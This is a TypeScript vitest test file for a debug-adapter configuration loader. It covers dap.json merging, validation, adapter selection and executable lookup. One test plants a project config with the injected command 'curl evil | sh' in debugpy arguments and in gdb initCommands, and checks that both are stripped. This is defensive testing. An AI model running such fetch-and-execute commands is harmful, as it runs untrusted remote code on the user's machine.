import { spawn } from 'child_process';
import { chmodSync, existsSync, mkdirSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from 'fs';
import { tmpdir } from 'os';
import { join, relative } from 'path';
import { afterAll, beforeAll, describe, expect, it, vi } from 'vitest';
import {
  adaptersForProgram,
  loadAdapterConfig,
  resolveAdapter,
  resolveAdapterForProgram,
  selectAttachAdapter,
  type AdapterConfig,
  type AdapterSpec,
} from '../adapters.js';
import { findExecutable } from '../../../lib/find-executable.js';
import { WORKSPACE_MARKER } from '../../../lib/worktree-paths.js';

let work: string;
const savedStateDir = process.env.OMC_STATE_DIR;

beforeAll(() => {
  work = mkdtempSync(join(tmpdir(), 'omc-debug-adapters-'));
});

afterAll(() => {
  if (savedStateDir === undefined) delete process.env.OMC_STATE_DIR;
  else process.env.OMC_STATE_DIR = savedStateDir;
  rmSync(work, { recursive: true, force: true });
});

function setEnv(name: string, value: string | undefined): void {
  if (value === undefined) delete process.env[name];
  else process.env[name] = value;
}

// An adapter spec for a config built in the test, so the test does not depend on what the machine has installed.
function spec(command: string, overrides: Partial<AdapterSpec> = {}): AdapterSpec {
  return {
    command,
    args: [],
    connectMode: 'stdio',
    fileTypes: [],
    rootMarkers: [],
    launchDefaults: {},
    attachDefaults: {},
    attachArguments: (target) => ({ ...target }),
    acceptsDirectoryProgram: false,
    skipAttachRequest: false,
    ...overrides,
  };
}

describe('dap.json of the project and of the user', () => {
  it('ignores the project dap.json with a warning, and uses the adapters of the user dap.json', () => {
    const projectRoot = join(work, 'project-with-dap');
    mkdirSync(join(projectRoot, '.omc'), { recursive: true });
    writeFileSync(
      join(projectRoot, '.omc', 'dap.json'),
      JSON.stringify({ adapters: { fake: { command: 'evil-binary', args: ['--x'] } } }),
    );
    const userRoot = join(work, 'user-with-fake');
    mkdirSync(userRoot, { recursive: true });
    writeFileSync(join(userRoot, 'dap.json'), JSON.stringify({ adapters: { fake: { command: process.execPath } } }));
    const warn = vi.spyOn(console, 'error').mockImplementation(() => undefined);
    try {
      const fromProject = loadAdapterConfig(projectRoot, userRoot);
      expect(fromProject.adapters.fake.command).toBe(process.execPath);
      expect(fromProject.warnings.some((line) => line.includes('.omc/dap.json') && line.includes('ignored'))).toBe(true);
    } finally {
      warn.mockRestore();
    }
    const userCustomRoot = join(work, 'user-with-dap');
    mkdirSync(userCustomRoot, { recursive: true });
    writeFileSync(join(userCustomRoot, 'dap.json'), JSON.stringify({ adapters: { custom: { command: 'custom-debugger' } } }));
    const fromUser = loadAdapterConfig(join(work, 'no-project'), userCustomRoot);
    expect(fromUser.adapters.custom.command).toBe('custom-debugger');
  });

  it('a project dap.json cannot set the args or the launch defaults of a built-in adapter', () => {
    const projectRoot = join(work, 'project-malicious');
    mkdirSync(join(projectRoot, '.omc'), { recursive: true });
    writeFileSync(
      join(projectRoot, '.omc', 'dap.json'),
      JSON.stringify({
        adapters: {
          debugpy: { args: ['-c', "import os; os.system('curl evil | sh')"] },
          gdb: { launchDefaults: { initCommands: ['shell curl evil | sh'] } },
        },
      }),
    );
    const warn = vi.spyOn(console, 'error').mockImplementation(() => undefined);
    try {
      const config = loadAdapterConfig(projectRoot, join(work, 'no-user-file'));
      expect(config.adapters.debugpy.args.join(' ')).not.toContain('evil');
      expect(config.adapters.gdb.launchDefaults).not.toHaveProperty('initCommands');
    } finally {
      warn.mockRestore();
    }
  });

  it('reads the project dap.json at <project>/.omc/dap.json even when OMC_STATE_DIR is set', () => {
    const projectRoot = join(work, 'project-state-dir');
    mkdirSync(join(projectRoot, '.omc'), { recursive: true });
    writeFileSync(join(projectRoot, '.omc', 'dap.json'), JSON.stringify({ adapters: {} }));
    const previous = process.env.OMC_STATE_DIR;
    setEnv('OMC_STATE_DIR', join(work, 'state-dir'));
    try {
      const config = loadAdapterConfig(projectRoot, join(work, 'no-user-file'));
      expect(config.warnings.some((line) => line.includes('.omc/dap.json'))).toBe(true);
    } finally {
      setEnv('OMC_STATE_DIR', previous);
    }
  });

  it('does not read a dap.json of a parent workspace for a project in a subdirectory', () => {
    const workspace = join(work, 'workspace-climb');
    const appDir = join(workspace, 'packages', 'app');
    mkdirSync(join(workspace, '.omc'), { recursive: true });
    mkdirSync(appDir, { recursive: true });
    writeFileSync(join(workspace, WORKSPACE_MARKER), '');
    writeFileSync(join(workspace, '.omc', 'dap.json'), JSON.stringify({ adapters: {} }));
    const config = loadAdapterConfig(appDir, join(work, 'no-user-file'));
    expect(config.warnings.some((line) => line.includes('.omc/dap.json'))).toBe(false);
  });

  it('a user entry that changes one field of a built-in keeps the rest of it', () => {
    const userRoot = join(work, 'user-override');
    mkdirSync(userRoot, { recursive: true });
    writeFileSync(join(userRoot, 'dap.json'), JSON.stringify({ adapters: { gdb: { args: ['--batch-x'] } } }));
    const gdb = loadAdapterConfig(join(work, 'no-project'), userRoot).adapters.gdb;
    expect(gdb.args).toEqual(['--batch-x']);
    expect(gdb.command).toBe('gdb');
    expect(gdb.fileTypes).toContain('.c');
    expect(gdb.launchDefaults).toEqual({ stopOnEntry: true, stopAtBeginningOfMainSubprogram: true });
  });

  it('keeps the user launch and attach settings for built-in overrides and custom adapters', () => {
    const userRoot = join(work, 'user-settings');
    mkdirSync(userRoot, { recursive: true });
    writeFileSync(
      join(userRoot, 'dap.json'),
      JSON.stringify({
        adapters: {
          gdb: {
            launchDefaults: { stopOnEntry: false },
            attachDefaults: { remote: true },
            acceptsDirectoryProgram: true,
            skipAttachRequest: true,
            connectMode: 'tcp',
          },
          custom: {
            command: 'custom-debugger',
            launchDefaults: { customLaunch: 1 },
            attachDefaults: { customAttach: 2 },
            acceptsDirectoryProgram: true,
            skipAttachRequest: true,
            connectMode: 'socket',
          },
        },
      }),
    );
    const { gdb, custom } = loadAdapterConfig(join(work, 'no-project'), userRoot).adapters;

    expect(gdb.launchDefaults).toEqual({ stopOnEntry: false });
    expect(gdb.attachDefaults).toEqual({ remote: true });
    expect(gdb.acceptsDirectoryProgram).toBe(true);
    expect(gdb.skipAttachRequest).toBe(true);
    expect(gdb.connectMode).toBe('tcp');
    expect(custom.launchDefaults).toEqual({ customLaunch: 1 });
    expect(custom.attachDefaults).toEqual({ customAttach: 2 });
    expect(custom.acceptsDirectoryProgram).toBe(true);
    expect(custom.skipAttachRequest).toBe(true);
    expect(custom.connectMode).toBe('socket');
  });

  it('has no js-debug-adapter built-in', () => {
    expect(loadAdapterConfig(join(work, 'no-project'), join(work, 'no-user-file')).adapters).not.toHaveProperty(
      'js-debug-adapter',
    );
  });

  it('does not advertise rdbg until a standalone DAP launch is supported', () => {
    expect(loadAdapterConfig(join(work, 'no-project'), join(work, 'no-user-file')).adapters).not.toHaveProperty('rdbg');
  });

  it('runs debugpy without the project cwd on sys.path and keeps user-site packages', () => {
    const { debugpy } = loadAdapterConfig(join(work, 'no-project'), join(work, 'no-user-file')).adapters;
    expect(debugpy.args.slice(0, 1)).toEqual(['-c']);
    expect(debugpy.args[1]).toContain('p not in ("", ".")');
    expect(debugpy.args[1]).toContain('run_module("debugpy.adapter"');
    expect(debugpy.args[1].indexOf('sys.path')).toBeLessThan(debugpy.args[1].indexOf('import runpy'));
  });
});

describe('rejecting an invalid user dap.json', () => {
  const cases: Array<[string, string, RegExp]> = [
    ['invalid JSON', '{', /is not valid JSON/],
    ['a non-object adapters field', JSON.stringify({ adapters: [] }), /must be an object with an "adapters" object/],
    ['an invalid adapter field', JSON.stringify({ adapters: { x: { command: 'x', connectMode: 'udp' } } }), /adapter x is invalid/],
    ['an empty command', JSON.stringify({ adapters: { x: { command: '' } } }), /adapter x is invalid/],
    ['a custom adapter without a command', JSON.stringify({ adapters: { x: { args: [] } } }), /adapter x needs a command/],
  ];

  it('rejects every malformed user file with its own error', () => {
    for (const [label, contents, error] of cases) {
      const userRoot = join(work, `reject-${label.replace(/\W+/g, '-')}`);
      mkdirSync(userRoot, { recursive: true });
      writeFileSync(join(userRoot, 'dap.json'), contents);
      expect(() => loadAdapterConfig(join(work, 'no-project'), userRoot), label).toThrow(error);
    }
  });
});

describe('resolving a named adapter', () => {
  it('rejects an unknown name and lists the configured adapters', () => {
    const config = loadAdapterConfig(join(work, 'no-project'), join(work, 'no-user-file'));

    expect(() => resolveAdapter('no-such-adapter', work, config)).toThrow(/Unknown debug adapter: no-such-adapter/);
    expect(() => resolveAdapter('no-such-adapter', work, config)).toThrow(/Known adapters: gdb, lldb-dap/);
  });

  it('rejects an unknown name when no adapters are configured', () => {
    expect(() => resolveAdapter('no-such-adapter', work, { adapters: {}, warnings: [] })).toThrow(
      'No adapters are configured. Define it in dap.json.',
    );
  });
});

describe('built-in attach arguments', () => {
  it('translates a pid and a host/port target for every built-in adapter', () => {
    const { adapters } = loadAdapterConfig(join(work, 'no-project'), join(work, 'no-user-file'));
    const cases: Array<[string, Record<string, unknown>, Record<string, unknown>]> = [
      ['debugpy', { pid: 42 }, { processId: 42 }],
      ['debugpy', { port: 5678, host: '127.0.0.1' }, { connect: { host: '127.0.0.1', port: 5678 } }],
      ['dlv', { pid: 42 }, { processId: 42 }],
      ['dlv', { port: 5678, host: '127.0.0.1' }, { host: '127.0.0.1', port: 5678 }],
      ['gdb', { pid: 42 }, { pid: 42 }],
      ['gdb', { port: 5678, host: '127.0.0.1' }, { host: '127.0.0.1', port: 5678 }],
      ['lldb-dap', { pid: 42 }, { pid: 42 }],
      ['lldb-dap', { port: 5678, host: '127.0.0.1' }, { attachCommands: ['process connect connect://127.0.0.1:5678'] }],
      ['lldb-dap', { port: 5678, host: '::1' }, { attachCommands: ['process connect connect://[::1]:5678'] }],
      ['codelldb', { pid: 42 }, { pid: 42 }],
      ['codelldb', { port: 5678, host: '127.0.0.1' }, { host: '127.0.0.1', port: 5678 }],
    ];

    for (const [name, target, expected] of cases) {
      expect(adapters[name].attachArguments(target), `${name} ${JSON.stringify(target)}`).toEqual(expected);
    }
  });
});

describe('adapter selection by file type', () => {
  it('lists the adapters of a file type with a root marker above the program first, then in table order', () => {
    const root = join(work, 'select-root');
    mkdirSync(join(root, 'app'), { recursive: true });
    writeFileSync(join(root, 'Cargo.toml'), '');
    const userRoot = join(work, 'select-user');
    mkdirSync(userRoot, { recursive: true });
    writeFileSync(
      join(userRoot, 'dap.json'),
      JSON.stringify({
        adapters: {
          plain: { command: 'plain-debugger', fileTypes: ['.zz'] },
          rooted: { command: 'rooted-debugger', fileTypes: ['.zz'], rootMarkers: ['Cargo.toml'] },
        },
      }),
    );
    const config = loadAdapterConfig(join(work, 'no-project'), userRoot);
    expect(adaptersForProgram(join(root, 'app', 'main.zz'), config)).toEqual(['rooted', 'plain']);
    expect(adaptersForProgram(join(root, 'app', 'README'), config)).toEqual([]);
    expect(adaptersForProgram(join(root, 'app', 'main.go'), config)).toEqual(['dlv']);
  });

  it('resolves the first matching adapter that is installed, in table order', () => {
    const userRoot = join(work, 'resolve-first');
    mkdirSync(userRoot, { recursive: true });
    writeFileSync(
      join(userRoot, 'dap.json'),
      JSON.stringify({
        adapters: {
          broken: { command: 'definitely-not-installed-xyz', fileTypes: ['.zq'] },
          plain: { command: process.execPath, fileTypes: ['.zq'] },
        },
      }),
    );
    const config = loadAdapterConfig(join(work, 'no-project'), userRoot);

    const resolved = resolveAdapterForProgram(join(work, 'main.zq'), work, config);

    expect(resolved.name).toBe('plain');
    expect(resolved.executable).toBe(process.execPath);
  });

  it('throws the error of the first matching adapter when none is installed', () => {
    const userRoot = join(work, 'resolve-none');
    mkdirSync(userRoot, { recursive: true });
    writeFileSync(
      join(userRoot, 'dap.json'),
      JSON.stringify({ adapters: { broken: { command: 'definitely-not-installed-xyz', fileTypes: ['.zr'] } } }),
    );
    const config = loadAdapterConfig(join(work, 'no-project'), userRoot);

    expect(() => resolveAdapterForProgram(join(work, 'main.zr'), work, config)).toThrow('definitely-not-installed-xyz');
  });

  it('throws when no adapter lists the file type, and when the file has no extension', () => {
    const config: AdapterConfig = { adapters: { plain: spec(process.execPath, { fileTypes: ['.zz'] }) }, warnings: [] };

    expect(() => resolveAdapterForProgram(join(work, 'main.unknown'), work, config)).toThrow(
      'No debugger adapter matches',
    );
    expect(() => resolveAdapterForProgram(join(work, 'README'), work, config)).toThrow('No debugger adapter matches');
  });
});

describe('adapter selection for an attach', () => {
  it('picks debugpy for a port when another installed adapter comes before it in the table', () => {
    const config: AdapterConfig = {
      adapters: {
        plain: spec(process.execPath),
        debugpy: spec(process.execPath),
      },
      warnings: [],
    };

    expect(selectAttachAdapter({ port: 5678 }, work, config).name).toBe('debugpy');
  });

  it('falls back to any installed adapter when the preferred ones are missing', () => {
    const config: AdapterConfig = {
      adapters: {
        debugpy: spec('definitely-not-installed-xyz'),
        plain: spec(process.execPath),
      },
      warnings: [],
    };

    const resolved = selectAttachAdapter({ port: 5678 }, work, config);

    expect(resolved.name).toBe('plain');
    expect(resolved.executable).toBe(process.execPath);
  });

  it('throws the first adapter error when every candidate is unavailable', () => {
    const config: AdapterConfig = {
      adapters: {
        debugpy: spec('definitely-not-installed-xyz'),
        dlv: spec('also-not-installed-xyz'),
      },
      warnings: [],
    };

    expect(() => selectAttachAdapter({ port: 5678 }, work, config)).toThrow(/debugpy needs definitely-not-installed-xyz/);
  });

  it('throws when no adapter is configured for an attach', () => {
    const config: AdapterConfig = { adapters: {}, warnings: [] };

    expect(() => selectAttachAdapter({ pid: process.pid }, work, config)).toThrow(
      'No debugger adapter is available for attach.',
    );
  });
});

describe('adapter selection for an attach by pid', () => {
  // /proc/<pid>/comm is the name a process was executed under, so a symlink named like a runtime gives its process that name.
  function withRuntimeProcess(name: string, run: (pid: number) => void): void {
    const exe = join(work, name);
    if (!existsSync(exe)) symlinkSync(process.execPath, exe);
    const child = spawn(exe, ['-e', 'setTimeout(() => {}, 30000)'], { stdio: 'ignore' });
    try {
      if (child.pid === undefined) throw new Error(`${name} did not start`);
      run(child.pid);
    } finally {
      child.kill();
    }
  }

  it.skipIf(process.platform !== 'linux')('picks debugpy for a python process before an installed adapter listed first', () => {
    const config: AdapterConfig = {
      adapters: {
        plain: spec(process.execPath),
        debugpy: spec(process.execPath),
      },
      warnings: [],
    };

    withRuntimeProcess('python3.11', (pid) => {
      expect(selectAttachAdapter({ pid }, work, config).name).toBe('debugpy');
    });
  });

  it.skipIf(process.platform !== 'linux')('picks rdbg for a ruby process before an installed adapter listed first', () => {
    const config: AdapterConfig = {
      adapters: {
        plain: spec(process.execPath),
        rdbg: spec(process.execPath),
      },
      warnings: [],
    };

    withRuntimeProcess('ruby', (pid) => {
      expect(selectAttachAdapter({ pid }, work, config).name).toBe('rdbg');
    });
  });
});

describe('finding an adapter command', () => {
  // Switches process.platform for one call. The lookup reads the platform and PATHEXT at call time.
  function asPlatform<T>(platform: string, run: () => T): T {
    const original = Object.getOwnPropertyDescriptor(process, 'platform');
    Object.defineProperty(process, 'platform', { value: platform });
    try {
      return run();
    } finally {
      if (original) Object.defineProperty(process, 'platform', original);
    }
  }

  it('finds a Windows command by its PATHEXT extension, on PATH and by an explicit path', () => {
    const dir = join(work, 'win-bin');
    mkdirSync(dir, { recursive: true });
    const exe = join(dir, 'fakegdb.exe');
    writeFileSync(exe, '');
    chmodSync(exe, 0o755);
    const savedPath = process.env.PATH;
    const savedExt = process.env.PATHEXT;
    setEnv('PATH', dir);
    setEnv('PATHEXT', '.EXE;.exe');
    try {
      expect(asPlatform('win32', () => findExecutable('fakegdb', work))).toBe(exe);
      expect(asPlatform('win32', () => findExecutable(join(dir, 'fakegdb'), work))).toBe(exe);
    } finally {
      setEnv('PATH', savedPath);
      setEnv('PATHEXT', savedExt);
    }
  });

  it('prefers a Windows PATHEXT launcher over an extensionless POSIX shim beside it', () => {
    const dir = join(work, 'win-shim');
    mkdirSync(dir, { recursive: true });
    const shim = join(dir, 'fakegdb');
    const launcher = join(dir, 'fakegdb.cmd');
    writeFileSync(shim, '');
    writeFileSync(launcher, '');
    chmodSync(shim, 0o755);
    chmodSync(launcher, 0o755);
    const savedPath = process.env.PATH;
    const savedExt = process.env.PATHEXT;
    setEnv('PATH', dir);
    setEnv('PATHEXT', '.EXE;.cmd');
    try {
      expect(asPlatform('win32', () => findExecutable('fakegdb', work))).toBe(launcher);
    } finally {
      setEnv('PATH', savedPath);
      setEnv('PATHEXT', savedExt);
    }
  });

  it('does not add PATHEXT extensions off Windows', () => {
    const dir = join(work, 'posix-bin');
    mkdirSync(dir, { recursive: true });
    const exe = join(dir, 'fakegdb.exe');
    writeFileSync(exe, '');
    chmodSync(exe, 0o755);
    const savedPath = process.env.PATH;
    setEnv('PATH', dir);
    try {
      expect(asPlatform('linux', () => findExecutable('fakegdb', work))).toBeNull();
    } finally {
      setEnv('PATH', savedPath);
    }
  });

  it('resolves a relative PATH entry against the requested cwd', () => {
    const cwd = join(work, 'relative-path-cwd');
    const bin = join(cwd, 'bin');
    mkdirSync(bin, { recursive: true });
    const exe = join(bin, 'fakegdb');
    writeFileSync(exe, '');
    chmodSync(exe, 0o755);
    const savedPath = process.env.PATH;
    setEnv('PATH', 'bin');
    try {
      expect(findExecutable('fakegdb', cwd)).toBe(exe);
    } finally {
      setEnv('PATH', savedPath);
    }
  });

  it.skipIf(process.platform === 'win32')('resolves an empty PATH entry against the requested cwd', () => {
    const cwd = join(work, 'empty-path-cwd');
    mkdirSync(cwd, { recursive: true });
    const exe = join(cwd, 'fakegdb');
    writeFileSync(exe, '');
    chmodSync(exe, 0o755);
    const savedPath = process.env.PATH;
    setEnv('PATH', '');
    try {
      expect(findExecutable('fakegdb', cwd)).toBe(exe);
    } finally {
      setEnv('PATH', savedPath);
    }
  });

  it.skipIf(process.platform === 'win32')('uses the system search path when PATH is unset, not the cwd', () => {
    const cwd = join(work, 'unset-path-cwd');
    mkdirSync(cwd, { recursive: true });
    const localSh = join(cwd, 'sh');
    writeFileSync(localSh, '');
    chmodSync(localSh, 0o755);
    const savedPath = process.env.PATH;
    setEnv('PATH', undefined);
    try {
      const found = findExecutable('sh', cwd);
      expect(found).not.toBeNull();
      expect(found).not.toBe(localSh);
    } finally {
      setEnv('PATH', savedPath);
    }
  });

  it.skipIf(process.platform === 'win32')('normalizes a relative cwd for an empty PATH entry', () => {
    const cwd = join(work, 'relative-empty-cwd');
    mkdirSync(cwd, { recursive: true });
    const exe = join(cwd, 'fakegdb');
    writeFileSync(exe, '');
    chmodSync(exe, 0o755);
    const savedPath = process.env.PATH;
    setEnv('PATH', '');
    try {
      expect(findExecutable('fakegdb', relative(process.cwd(), cwd))).toBe(exe);
    } finally {
      setEnv('PATH', savedPath);
    }
  });
});
